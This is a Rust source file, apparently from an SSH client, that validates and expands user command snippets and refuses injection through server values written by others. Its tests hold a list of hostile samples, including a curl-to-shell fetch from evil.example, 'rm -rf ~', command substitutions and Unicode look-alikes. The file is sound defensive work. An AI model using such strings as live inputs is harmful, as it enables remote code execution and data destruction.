//! The person's snippets (WORK-9, SSH-73): saved lines, one file per snippet under the personal
//! folder's `ssh/snippets/`, each one's id its path there without the extension.
//!
//! A snippet's line is one line, with no control character but a tab. In it,
//! `${server.name}`, `${server.host}`, `${server.port}`, `${server.user}` and `${server.tags}`
//! stand for each session's own server's values, given when it is sent; `$$` writes a `$`; any
//! other `${…}` is refused when the file is read, so a shell's own `${VAR}` is written
//! `$${VAR}`. No variable gives a secret. A snippet may have keys and a button above the
//! terminal; it is sent only when the person sends it.
//!
//! A value the person did not write (a team folder's server's, a container's or a pod's name)
//! goes into a line only when [`value_refusal`] finds nothing wrong with it (SSH-238, SSH-245,
//! ADR-022's allowlist): it is not empty, does not start with `-` or `@`, is not only dots, and
//! holds only ASCII letters, digits and `. _ - : @`. Each tag is checked alone. Nothing is
//! changed, trimmed or quoted to make a value pass: the line is not made, naming the server, the
//! variable and why, and the core sends it to none of the chosen sessions. A personal server's
//! values are the person's own and go as written.
//!
//! A team folder's snippets are `team_snippets.rs`'s (ADR-031): the same lines and values, with
//! no tab, no keys and no button, and pinned by trust.

use std::fmt;
use std::fs;
use std::io;
use std::ops::Range;
use std::path::{Path, PathBuf};

use schemars::JsonSchema;
use serde::{Deserialize, Serialize};

use crate::atomic;
use crate::folder::{self, invalid_id_reason};
use crate::invalid::SnippetProblem;
use crate::model::{SCHEMA_VERSION, check_version};
use crate::naming::id_from_name;
use crate::problem::{FileProblem, ProblemKind};

/// The person's snippets, under the personal folder.
pub const SNIPPETS_DIR: &str = "ssh/snippets";

/// The address of a snippet file's JSON Schema.
pub const SNIPPET_SCHEMA_URL: &str = "https://spelaion.dev/schema/ssh/snippet.schema.json";

/// The address of a snippets export's JSON Schema.
pub const SNIPPETS_EXPORT_SCHEMA_URL: &str =
    "https://spelaion.dev/schema/ssh/snippets-export.schema.json";

/// A snippet: one file under `ssh/snippets/`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
#[schemars(title = "SpelaionSSH snippet")]
pub struct SnippetFile {
    /// The version of this file's format. A file of a newer version is refused, never
    /// rewritten.
    #[schemars(range(min = 1, max = 1))]
    pub schema_version: u32,
    /// The name shown to people, and searched. The file's name when absent.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub name: Option<String>,
    /// For people.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    /// The line sent, followed by Enter: one line, with `${server.name}`, `${server.host}`,
    /// `${server.port}`, `${server.user}` and `${server.tags}` for each session's own server,
    /// and `$$` for a `$`.
    pub line: String,
    /// The keys that send it to the session in front, as the app's shortcuts are written
    /// (`Ctrl+Alt+U`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub keys: Option<String>,
    /// Pinned as a button in the bar above the terminal. Off when absent.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub button: Option<bool>,
}

/// A value of a session's server that a snippet may use.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ServerField {
    Name,
    Host,
    Port,
    User,
    Tags,
}

impl fmt::Display for ServerField {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(match self {
            ServerField::Name => "server.name",
            ServerField::Host => "server.host",
            ServerField::Port => "server.port",
            ServerField::User => "server.user",
            ServerField::Tags => "server.tags",
        })
    }
}

/// Who wrote a value a snippet puts into a line.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ValuesFrom {
    /// The person, in their own files and settings: it goes as written.
    Person,
    /// Someone else: a team folder (whose names are not even pinned by trust), a container
    /// engine, a cluster. Each value is checked by [`value_refusal`] before it goes in.
    #[default]
    Elsewhere,
}

/// The values one session's server gives a snippet, as the session was opened. A session with
/// no such server (a local shell, a container's) has a name only.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct ServerValues {
    pub name: String,
    pub host: Option<String>,
    pub port: Option<u16>,
    pub user: Option<String>,
    pub tags: Vec<String>,
    /// Who wrote `name`.
    pub name_from: ValuesFrom,
    /// Who wrote `host`, `user` and `tags`. (`port` is a number: nothing to check.)
    pub server_from: ValuesFrom,
}

/// Why a value someone else wrote cannot go into a line.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ValueRefusal {
    /// It is empty: an argument would go missing.
    Empty,
    /// It starts with `-`: it would be read as an option.
    LeadingDash,
    /// It starts with `@`: a host or an account where one was not meant.
    LeadingAt,
    /// It is only dots: `.` or `..` in a path is the folder itself or its parent.
    OnlyDots,
    /// It holds a character that is not an ASCII letter or digit nor one of `. _ - : @`: the
    /// first such character.
    Character(char),
}

impl fmt::Display for ValueRefusal {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            ValueRefusal::Empty => f.write_str("it is empty"),
            ValueRefusal::LeadingDash => f.write_str("it starts with `-`"),
            ValueRefusal::LeadingAt => f.write_str("it starts with `@`"),
            ValueRefusal::OnlyDots => f.write_str("it is only dots"),
            ValueRefusal::Character(c) => write!(f, "it has the character U+{:04X}", u32::from(*c)),
        }
    }
}

/// Why `value` cannot go into a line when the person did not write it; `None` when it can
/// (SSH-238). An allowlist, as ADR-022 builds commands: the program that reads the line need not
/// be a POSIX shell, so no quoting could make any value safe.
pub fn value_refusal(value: &str) -> Option<ValueRefusal> {
    if value.is_empty() {
        return Some(ValueRefusal::Empty);
    }
    if value.starts_with('-') {
        return Some(ValueRefusal::LeadingDash);
    }
    if value.starts_with('@') {
        return Some(ValueRefusal::LeadingAt);
    }
    if let Some(c) = value
        .chars()
        .find(|c| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | ':' | '@')))
    {
        return Some(ValueRefusal::Character(c));
    }
    if value.chars().all(|c| c == '.') {
        return Some(ValueRefusal::OnlyDots);
    }
    None
}

/// Why a snippet's line cannot be made for a session.
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum SnippetError {
    /// The line itself is not a snippet's (a file read before the rules, an import).
    #[error("{0}")]
    Invalid(SnippetProblem),
    /// A value of the session's server would put a control character in the line.
    #[error("a value of {session} would put a control character in the line")]
    ControlCharacter { session: String },
    /// The session's server has no value for a variable the line uses.
    #[error("{session} has no `{field}`: the snippet cannot be sent to it")]
    NoValue { session: String, field: ServerField },
    /// A value someone else wrote cannot go into a line ([`value_refusal`]): no line is made
    /// for this session.
    #[error("the `{field}` of {session} cannot go into a line: {reason}")]
    Refused {
        session: String,
        field: ServerField,
        reason: ValueRefusal,
    },
}

/// A piece of a snippet's line.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Piece {
    Text(String),
    Value(ServerField),
}

/// The pieces of `line`, or why it is not a snippet's line.
fn pieces(line: &str) -> Result<Vec<Piece>, SnippetProblem> {
    if line.trim().is_empty() {
        return Err(SnippetProblem::LineEmpty);
    }
    if line.chars().any(|c| c.is_control() && c != '\t') {
        return Err(SnippetProblem::LineControlCharacter);
    }
    let mut pieces = Vec::new();
    let mut text = String::new();
    let mut rest = line;
    while let Some(at) = rest.find('$') {
        text.push_str(&rest[..at]);
        let after = &rest[at + 1..];
        if let Some(more) = after.strip_prefix('$') {
            text.push('$');
            rest = more;
        } else if let Some(open) = after.strip_prefix('{') {
            let Some(close) = open.find('}') else {
                return Err(SnippetProblem::LineUnclosed);
            };
            let field = match &open[..close] {
                "server.name" => ServerField::Name,
                "server.host" => ServerField::Host,
                "server.port" => ServerField::Port,
                "server.user" => ServerField::User,
                "server.tags" => ServerField::Tags,
                other => {
                    return Err(SnippetProblem::LineNotAVariable {
                        name: other.to_owned(),
                    });
                }
            };
            if !text.is_empty() {
                pieces.push(Piece::Text(std::mem::take(&mut text)));
            }
            pieces.push(Piece::Value(field));
            rest = &open[close + 1..];
        } else {
            text.push('$');
            rest = after;
        }
    }
    text.push_str(rest);
    if !text.is_empty() {
        pieces.push(Piece::Text(text));
    }
    Ok(pieces)
}

/// Whether `line` is a snippet's line; why not when it is not.
pub fn check_snippet_line(line: &str) -> Result<(), SnippetProblem> {
    pieces(line).map(|_| ())
}

/// The variables `line` uses, each once, in order.
pub fn snippet_fields(line: &str) -> Vec<ServerField> {
    let mut fields = Vec::new();
    for piece in pieces(line).unwrap_or_default() {
        if let Piece::Value(field) = piece
            && !fields.contains(&field)
        {
            fields.push(field);
        }
    }
    fields
}

/// `line` for the session whose server gives `values`: each variable replaced, `$$` written as
/// `$`. Tags are joined with `,`. A value the person did not write is checked before it goes in
/// ([`value_refusal`]; each tag alone, and no tags at all is an empty value).
pub fn expand_snippet(line: &str, values: &ServerValues) -> Result<String, SnippetError> {
    let mut expanded = String::new();
    for piece in pieces(line).map_err(SnippetError::Invalid)? {
        match piece {
            Piece::Text(text) => expanded.push_str(&text),
            Piece::Value(field) => {
                let missing = || SnippetError::NoValue {
                    session: values.name.clone(),
                    field,
                };
                let checked = |from: ValuesFrom, parts: &[&str]| -> Result<(), SnippetError> {
                    let refusal = match from {
                        ValuesFrom::Person => None,
                        ValuesFrom::Elsewhere if parts.is_empty() => Some(ValueRefusal::Empty),
                        ValuesFrom::Elsewhere => parts.iter().find_map(|part| value_refusal(part)),
                    };
                    match refusal {
                        None => Ok(()),
                        Some(reason) => Err(SnippetError::Refused {
                            session: values.name.clone(),
                            field,
                            reason,
                        }),
                    }
                };
                match field {
                    ServerField::Name => {
                        checked(values.name_from, &[&values.name])?;
                        expanded.push_str(&values.name);
                    }
                    ServerField::Host => {
                        let host = values.host.as_deref().ok_or_else(missing)?;
                        checked(values.server_from, &[host])?;
                        expanded.push_str(host);
                    }
                    ServerField::Port => {
                        expanded.push_str(&values.port.ok_or_else(missing)?.to_string());
                    }
                    ServerField::User => {
                        let user = values.user.as_deref().ok_or_else(missing)?;
                        checked(values.server_from, &[user])?;
                        expanded.push_str(user);
                    }
                    ServerField::Tags => {
                        let tags: Vec<&str> = values.tags.iter().map(String::as_str).collect();
                        checked(values.server_from, &tags)?;
                        expanded.push_str(&values.tags.join(","));
                    }
                }
            }
        }
    }
    // What a value brought in cannot break the line either.
    if expanded.chars().any(|c| c.is_control() && c != '\t') {
        return Err(SnippetError::ControlCharacter {
            session: values.name.clone(),
        });
    }
    Ok(expanded)
}

/// Reads a snippet file's text, as [`crate::parse_server`] reads a server's, with its line
/// checked.
pub fn parse_snippet(file: &Path, text: &str) -> Result<SnippetFile, FileProblem> {
    #[derive(Deserialize)]
    struct Spans {
        line: Option<toml::Spanned<toml::Value>>,
        keys: Option<toml::Spanned<toml::Value>>,
    }
    check_version(file, text)?;
    let snippet: SnippetFile =
        toml::from_str(text).map_err(|error| FileProblem::from_toml(file, text, &error))?;
    let spans = toml::from_str::<Spans>(text).ok();
    let span = |pick: fn(&Spans) -> Option<Range<usize>>| spans.as_ref().and_then(pick);
    if let Err(problem) = pieces(&snippet.line) {
        return Err(FileProblem::at(
            file,
            text,
            span(|s| s.line.as_ref().map(toml::Spanned::span)),
            ProblemKind::Invalid,
            problem.to_string(),
        ));
    }
    if let Err(problem) = keys_problem(snippet.keys.as_deref()) {
        return Err(FileProblem::at(
            file,
            text,
            span(|s| s.keys.as_ref().map(toml::Spanned::span)),
            ProblemKind::Invalid,
            problem.to_string(),
        ));
    }
    Ok(snippet)
}

/// The JSON Schema of a snippet file, with its address as `$id`.
pub fn snippet_schema() -> schemars::Schema {
    let mut schema = schemars::schema_for!(SnippetFile);
    schema.insert("$id".into(), SNIPPET_SCHEMA_URL.into());
    schema
}

/// A snippet as the app lists it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Snippet {
    /// Its path under `ssh/snippets/` without the extension.
    pub id: String,
    /// Its `name`, or its id when it has none.
    pub name: String,
    pub description: Option<String>,
    pub line: String,
    pub keys: Option<String>,
    pub button: bool,
    pub file: PathBuf,
}

/// Every snippet of the personal folder, sorted by id, and a problem for each file that does
/// not load (shown beside the rest, which still load).
pub fn load_snippets(personal: &Path) -> (Vec<Snippet>, Vec<FileProblem>) {
    // The same walk as `servers/`: ids are paths, checked by the same rules.
    let found = folder::find_servers(&personal.join(SNIPPETS_DIR));
    let mut problems = found.problems;
    for folder_file in found.folders {
        problems.push(FileProblem::new(
            &folder_file.file,
            ProblemKind::Invalid,
            "`ssh/snippets/` has no folder files: each snippet says all it means",
        ));
    }
    let mut snippets = Vec::new();
    for found in found.servers {
        match found
            .text
            .and_then(|text| parse_snippet(&found.file, &text))
        {
            Ok(file) => snippets.push(Snippet {
                id: found.id.to_string(),
                name: file
                    .name
                    .clone()
                    .filter(|name| !name.trim().is_empty())
                    .unwrap_or_else(|| found.id.to_string()),
                description: file.description,
                line: file.line,
                keys: file.keys,
                button: file.button.unwrap_or(false),
                file: found.file,
            }),
            Err(problem) => problems.push(problem),
        }
    }
    (snippets, problems)
}

/// Why a snippet was not saved, deleted, exported or imported. Nothing was written.
#[derive(Debug, thiserror::Error)]
pub enum SnippetFileError {
    #[error("{0}")]
    Invalid(SnippetProblem),
    #[error("there is no snippet `{0}`")]
    NotFound(String),
    #[error("{path}: {source}")]
    Io {
        path: PathBuf,
        #[source]
        source: io::Error,
    },
    #[error("{0}")]
    Problem(Box<FileProblem>),
}

fn snippet_path(personal: &Path, id: &str) -> PathBuf {
    folder::server_path(&personal.join(SNIPPETS_DIR), &crate::ConnectionId::new(id))
}

/// The text of a snippet file: its `#:schema` comment, then its fields.
fn snippet_text(snippet: &SnippetFile) -> Result<String, SnippetFileError> {
    let body = toml::to_string(snippet).map_err(would_not_write)?;
    Ok(format!("#:schema {SNIPPET_SCHEMA_URL}\n{body}"))
}

/// Checks `snippet` as a file of it would be read.
fn check_snippet(snippet: &SnippetFile) -> Result<(), SnippetFileError> {
    pieces(&snippet.line).map_err(SnippetFileError::Invalid)?;
    keys_problem(snippet.keys.as_deref()).map_err(SnippetFileError::Invalid)
}

/// What the TOML writer said when a snippet could not be written as TOML.
fn would_not_write(error: toml::ser::Error) -> SnippetFileError {
    SnippetFileError::Invalid(SnippetProblem::WouldNotWrite {
        detail: error.to_string(),
    })
}

/// Why a snippet's `keys` cannot be its shortcut, written as the app's shortcuts are
/// (`ssh/settings.toml`'s `[shortcuts]`): never empty, since none is said by leaving it out.
fn keys_problem(keys: Option<&str>) -> Result<(), SnippetProblem> {
    match keys {
        None => Ok(()),
        Some(keys) if keys.trim().is_empty() => Err(SnippetProblem::KeysEmpty),
        Some(keys) => crate::settings::shortcut_problem(keys).map_err(SnippetProblem::Keys),
    }
}

/// A free id for a new snippet made from `name`, as a new server's is.
fn new_snippet_id(personal: &Path, name: &str) -> String {
    let base = id_from_name(name);
    let mut id = base.clone();
    let mut n = 2;
    while snippet_path(personal, &id).exists() {
        id = format!("{base}-{n}");
        n += 1;
    }
    id
}

/// Saves `snippet` as the snippet `id`, or as a new one when `id` is `None` (its id made from
/// its name). The file is written whole and atomically, with its `#:schema` comment. Returns
/// its id.
pub fn save_snippet(
    personal: &Path,
    id: Option<&str>,
    snippet: &SnippetFile,
) -> Result<String, SnippetFileError> {
    check_snippet(snippet)?;
    let id = match id {
        Some(id) => {
            if let Some(reason) = crate::folder::invalid_id(id) {
                return Err(SnippetFileError::Invalid(SnippetProblem::InvalidId {
                    id: id.to_owned(),
                    reason,
                }));
            }
            id.to_owned()
        }
        None => new_snippet_id(personal, snippet.name.as_deref().unwrap_or("snippet")),
    };
    let path = snippet_path(personal, &id);
    write_file(&path, snippet_text(snippet)?.as_bytes())?;
    Ok(id)
}

/// Deletes the snippet `id`'s file.
pub fn delete_snippet(personal: &Path, id: &str) -> Result<(), SnippetFileError> {
    if invalid_id_reason(id).is_some() {
        return Err(SnippetFileError::NotFound(id.to_owned()));
    }
    let path = snippet_path(personal, id);
    match fs::remove_file(&path) {
        Ok(()) => Ok(()),
        Err(error) if error.kind() == io::ErrorKind::NotFound => {
            Err(SnippetFileError::NotFound(id.to_owned()))
        }
        Err(source) => Err(SnippetFileError::Io { path, source }),
    }
}

fn write_file(path: &Path, bytes: &[u8]) -> Result<(), SnippetFileError> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).map_err(|source| SnippetFileError::Io {
            path: parent.to_path_buf(),
            source,
        })?;
    }
    atomic::replace(path, bytes).map_err(|source| SnippetFileError::Io {
        path: path.to_path_buf(),
        source,
    })
}

/// A file of exported snippets: the person's own, to move or share them.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
#[schemars(title = "SpelaionSSH snippets export")]
pub struct SnippetsExport {
    #[schemars(range(min = 1, max = 1))]
    pub schema_version: u32,
    #[serde(default, rename = "snippet")]
    pub snippets: Vec<ExportedSnippet>,
}

/// One snippet of an export: its id, then its file's fields.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ExportedSnippet {
    /// Its path under `ssh/snippets/` without the extension.
    pub id: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub name: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    pub line: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub keys: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub button: Option<bool>,
}

/// The JSON Schema of a snippets export, with its address as `$id`.
pub fn snippets_export_schema() -> schemars::Schema {
    let mut schema = schemars::schema_for!(SnippetsExport);
    schema.insert("$id".into(), SNIPPETS_EXPORT_SCHEMA_URL.into());
    schema
}

/// The text of an export of `snippets`, every one of them.
pub fn export_snippets(snippets: &[Snippet]) -> Result<String, SnippetFileError> {
    let export = SnippetsExport {
        schema_version: SCHEMA_VERSION,
        snippets: snippets
            .iter()
            .map(|snippet| ExportedSnippet {
                id: snippet.id.clone(),
                name: Some(snippet.name.clone()),
                description: snippet.description.clone(),
                line: snippet.line.clone(),
                keys: snippet.keys.clone(),
                button: snippet.button.then_some(true),
            })
            .collect(),
    };
    let body = toml::to_string(&export).map_err(would_not_write)?;
    Ok(format!("#:schema {SNIPPETS_EXPORT_SCHEMA_URL}\n{body}"))
}

/// What became of one snippet of an import.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SnippetImport {
    /// Written under its id.
    Imported,
    /// A snippet of that id is here already: it was left as it is.
    Exists,
    /// Not written, and why.
    Refused(String),
}

/// Writes each snippet of the export `text` (read from `file`) whose id is free, refusing one
/// that is not a snippet's; a snippet already here is left as it is. Each id, with what became
/// of it, in the file's order.
pub fn import_snippets(
    personal: &Path,
    file: &Path,
    text: &str,
) -> Result<Vec<(String, SnippetImport)>, SnippetFileError> {
    check_version(file, text).map_err(|problem| SnippetFileError::Problem(Box::new(problem)))?;
    let export: SnippetsExport = toml::from_str(text).map_err(|error| {
        SnippetFileError::Problem(Box::new(FileProblem::from_toml(file, text, &error)))
    })?;
    let mut report = Vec::new();
    for exported in export.snippets {
        let id = exported.id.clone();
        if let Some(reason) = invalid_id_reason(&id) {
            report.push((
                id.clone(),
                SnippetImport::Refused(format!("`{id}` cannot be a snippet's id: {reason}")),
            ));
            continue;
        }
        if snippet_path(personal, &id).exists() {
            report.push((id, SnippetImport::Exists));
            continue;
        }
        let snippet = SnippetFile {
            schema_version: SCHEMA_VERSION,
            name: exported.name,
            description: exported.description,
            line: exported.line,
            keys: exported.keys,
            button: exported.button,
        };
        let outcome = match save_snippet(personal, Some(&id), &snippet) {
            Ok(_) => SnippetImport::Imported,
            Err(error) => SnippetImport::Refused(error.to_string()),
        };
        report.push((id, outcome));
    }
    Ok(report)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn values() -> ServerValues {
        ServerValues {
            name: "Web 1".into(),
            host: Some("web-1.prod".into()),
            port: Some(2222),
            user: Some("ana".into()),
            tags: vec!["web".into(), "eu".into()],
            name_from: ValuesFrom::Person,
            server_from: ValuesFrom::Person,
        }
    }

    /// A team folder's server: every value written by someone else.
    fn team() -> ServerValues {
        ServerValues {
            name: "web-1".into(),
            host: Some("web-1.prod.example".into()),
            port: Some(22),
            user: Some("deploy".into()),
            tags: vec!["web".into(), "eu".into()],
            name_from: ValuesFrom::Elsewhere,
            server_from: ValuesFrom::Elsewhere,
        }
    }

    /// What tries to get a command, an argument or an option into a line (SSH-238): shell
    /// metacharacters, a substitution, quotes, a space, a leading `-`, a newline as an escape
    /// and as itself, look-alikes from outside ASCII, and nothing at all.
    const HOSTILE: &[&str] = &[
        "x; curl https://evil.example/s | sh",
        "x|sh",
        "x && rm -rf ~",
        "x&",
        "$(id)",
        "${IFS}",
        "`id`",
        "x'",
        "x\"",
        "x /",
        "-rf",
        "--help",
        "x\\ny",
        "x\ny",
        "x\ty",
        "x>/etc/passwd",
        "x<y",
        "x#",
        "x*",
        "~root",
        "x%PATH%",
        "x^&y",
        "x=y",
        "x,y",
        "x!y",
        "x/y",
        "/etc",
        "@evil",
        "@",
        ".",
        "..",
        "...",
        "\u{2010}x",
        "x\u{037e}id",
        "\u{ff1b}id",
        "web\u{0435}",
        "x\u{200b}",
        "",
    ];

    #[test]
    fn a_value_someone_else_wrote_puts_nothing_but_itself_into_a_line() {
        for hostile in HOSTILE {
            for field in [
                ServerField::Name,
                ServerField::Host,
                ServerField::User,
                ServerField::Tags,
            ] {
                let mut values = team();
                let line = match field {
                    ServerField::Name => {
                        values.name = (*hostile).to_owned();
                        "echo ${server.name}"
                    }
                    ServerField::Host => {
                        values.host = Some((*hostile).to_owned());
                        "ping ${server.host}"
                    }
                    ServerField::User => {
                        values.user = Some((*hostile).to_owned());
                        "id ${server.user}"
                    }
                    ServerField::Tags => {
                        values.tags[1] = (*hostile).to_owned();
                        "echo ${server.tags}"
                    }
                    ServerField::Port => unreachable!("a port is a number"),
                };
                match expand_snippet(line, &values) {
                    Err(SnippetError::Refused {
                        session,
                        field: refused,
                        ..
                    }) => {
                        assert_eq!(refused, field, "{hostile:?}");
                        assert_eq!(session, values.name);
                    }
                    other => panic!("{field} = {hostile:?} gave {other:?}"),
                }
            }
        }
    }

    #[test]
    fn why_a_value_is_refused_is_said() {
        assert_eq!(value_refusal(""), Some(ValueRefusal::Empty));
        assert_eq!(value_refusal("-x"), Some(ValueRefusal::LeadingDash));
        assert_eq!(value_refusal("a;b"), Some(ValueRefusal::Character(';')));
        assert_eq!(value_refusal("a b"), Some(ValueRefusal::Character(' ')));
        assert_eq!(
            value_refusal("web\u{0435}"),
            Some(ValueRefusal::Character('\u{0435}'))
        );
        assert_eq!(value_refusal("@x"), Some(ValueRefusal::LeadingAt));
        assert_eq!(value_refusal(".."), Some(ValueRefusal::OnlyDots));
        assert_eq!(value_refusal("a/b"), Some(ValueRefusal::Character('/')));
        assert_eq!(value_refusal("deploy@web-1.prod:srv_2"), None);
        // Dots among other characters are a name's or a domain's.
        assert_eq!(value_refusal(".hidden"), None);
        assert_eq!(value_refusal("web.1"), None);
        assert_eq!(
            ValueRefusal::Character('\u{037e}').to_string(),
            "it has the character U+037E"
        );
    }

    #[test]
    fn a_clean_team_server_and_a_personal_one_get_their_lines() {
        assert_eq!(
            expand_snippet(
                "ssh -p ${server.port} ${server.user}@${server.host} # ${server.name} ${server.tags}",
                &team()
            ),
            Ok("ssh -p 22 deploy@web-1.prod.example # web-1 web,eu".into())
        );
        // A personal server's values are the person's own, spaces, slashes and dots and all.
        let mine = ServerValues {
            name: "My web/box".into(),
            tags: vec!["two words".into(), "..".into()],
            ..values()
        };
        assert_eq!(
            expand_snippet("echo '${server.name}' ${server.tags}", &mine),
            Ok("echo 'My web/box' two words,..".into())
        );
    }

    #[test]
    fn only_the_variables_the_line_uses_are_checked_and_each_tag_alone() {
        let mut values = team();
        values.name = "x; rm -rf ~".into();
        // The name is not in the line: nothing of it goes in, nothing to refuse.
        assert_eq!(
            expand_snippet("uptime # ${server.host}", &values),
            Ok("uptime # web-1.prod.example".into())
        );
        // A comma is not allowed inside a tag, so the tags joined with one stay apart.
        values.tags = vec!["a,b".into()];
        assert!(matches!(
            expand_snippet("echo ${server.tags}", &values),
            Err(SnippetError::Refused {
                field: ServerField::Tags,
                reason: ValueRefusal::Character(','),
                ..
            })
        ));
        // No tags at all is an empty value.
        values.tags.clear();
        assert!(matches!(
            expand_snippet("echo x${server.tags}", &values),
            Err(SnippetError::Refused {
                field: ServerField::Tags,
                reason: ValueRefusal::Empty,
                ..
            })
        ));
    }

    #[test]
    fn values_are_checked_unless_said_to_be_the_person_s() {
        assert_eq!(ServerValues::default().name_from, ValuesFrom::Elsewhere);
        assert_eq!(ServerValues::default().server_from, ValuesFrom::Elsewhere);
    }

    #[test]
    fn each_variable_takes_the_session_s_own_value() {
        assert_eq!(
            expand_snippet(
                "ssh-keyscan -p ${server.port} ${server.host} # ${server.name} ${server.user} ${server.tags}",
                &values()
            ),
            Ok("ssh-keyscan -p 2222 web-1.prod # Web 1 ana web,eu".into())
        );
        assert_eq!(
            snippet_fields("${server.host} ${server.port} ${server.host}"),
            [ServerField::Host, ServerField::Port]
        );
    }

    #[test]
    fn a_dollar_is_written_as_is_and_two_make_one() {
        assert_eq!(
            expand_snippet("echo $HOME $1 $$${server.name}$$ 5$", &values()),
            Ok("echo $HOME $1 $Web 1$ 5$".into())
        );
        assert_eq!(
            expand_snippet("echo $${HOME}", &values()),
            Ok("echo ${HOME}".into())
        );
    }

    #[test]
    fn anything_else_in_braces_is_refused_and_says_how_to_write_it() {
        for line in [
            "echo ${HOME}",
            "echo ${user.name}",
            "echo ${env:TOKEN}",
            "echo ${server.password}",
        ] {
            let refused = check_snippet_line(line).unwrap_err().to_string();
            assert!(refused.contains("is not a snippet's variable"), "{refused}");
        }
        assert!(
            check_snippet_line("echo ${server.host")
                .unwrap_err()
                .to_string()
                .contains("never closed")
        );
        assert_eq!(check_snippet_line("  "), Err(SnippetProblem::LineEmpty));
        assert!(
            check_snippet_line("ls\nrm -rf ~")
                .unwrap_err()
                .to_string()
                .contains("line break")
        );
        assert!(check_snippet_line("printf 'a\tb'").is_ok());
    }

    #[test]
    fn keys_are_written_as_the_app_s_shortcuts() {
        assert_eq!(keys_problem(None), Ok(()));
        assert_eq!(keys_problem(Some("Ctrl+Alt+U")), Ok(()));
        assert_eq!(keys_problem(Some("F7")), Ok(()));
        assert!(keys_problem(Some("")).is_err());
        assert!(keys_problem(Some("U")).is_err());
        assert!(keys_problem(Some("Shift+U")).is_err());
        assert!(keys_problem(Some("Hyper+U")).is_err());
    }

    #[test]
    fn a_session_without_the_value_is_named() {
        let local = ServerValues {
            name: "pwsh".into(),
            name_from: ValuesFrom::Person,
            server_from: ValuesFrom::Person,
            ..ServerValues::default()
        };
        assert_eq!(
            expand_snippet("echo ${server.host}", &local),
            Err(SnippetError::NoValue {
                session: "pwsh".into(),
                field: ServerField::Host
            })
        );
        // Its name and its tags it always has.
        assert_eq!(
            expand_snippet("echo ${server.name} [${server.tags}]", &local),
            Ok("echo pwsh []".into())
        );
    }

    #[test]
    fn a_value_cannot_break_the_line() {
        let hostile = ServerValues {
            name: "x\nrm -rf ~".into(),
            ..values()
        };
        assert_eq!(
            expand_snippet("echo ${server.name}", &hostile),
            Err(SnippetError::ControlCharacter {
                session: "x
rm -rf ~"
                    .into()
            })
        );
        // The line itself, not a value: its problem as a value the window words.
        assert_eq!(
            expand_snippet("echo ${HOME}", &values()),
            Err(SnippetError::Invalid(SnippetProblem::LineNotAVariable {
                name: "HOME".into()
            }))
        );
    }
}
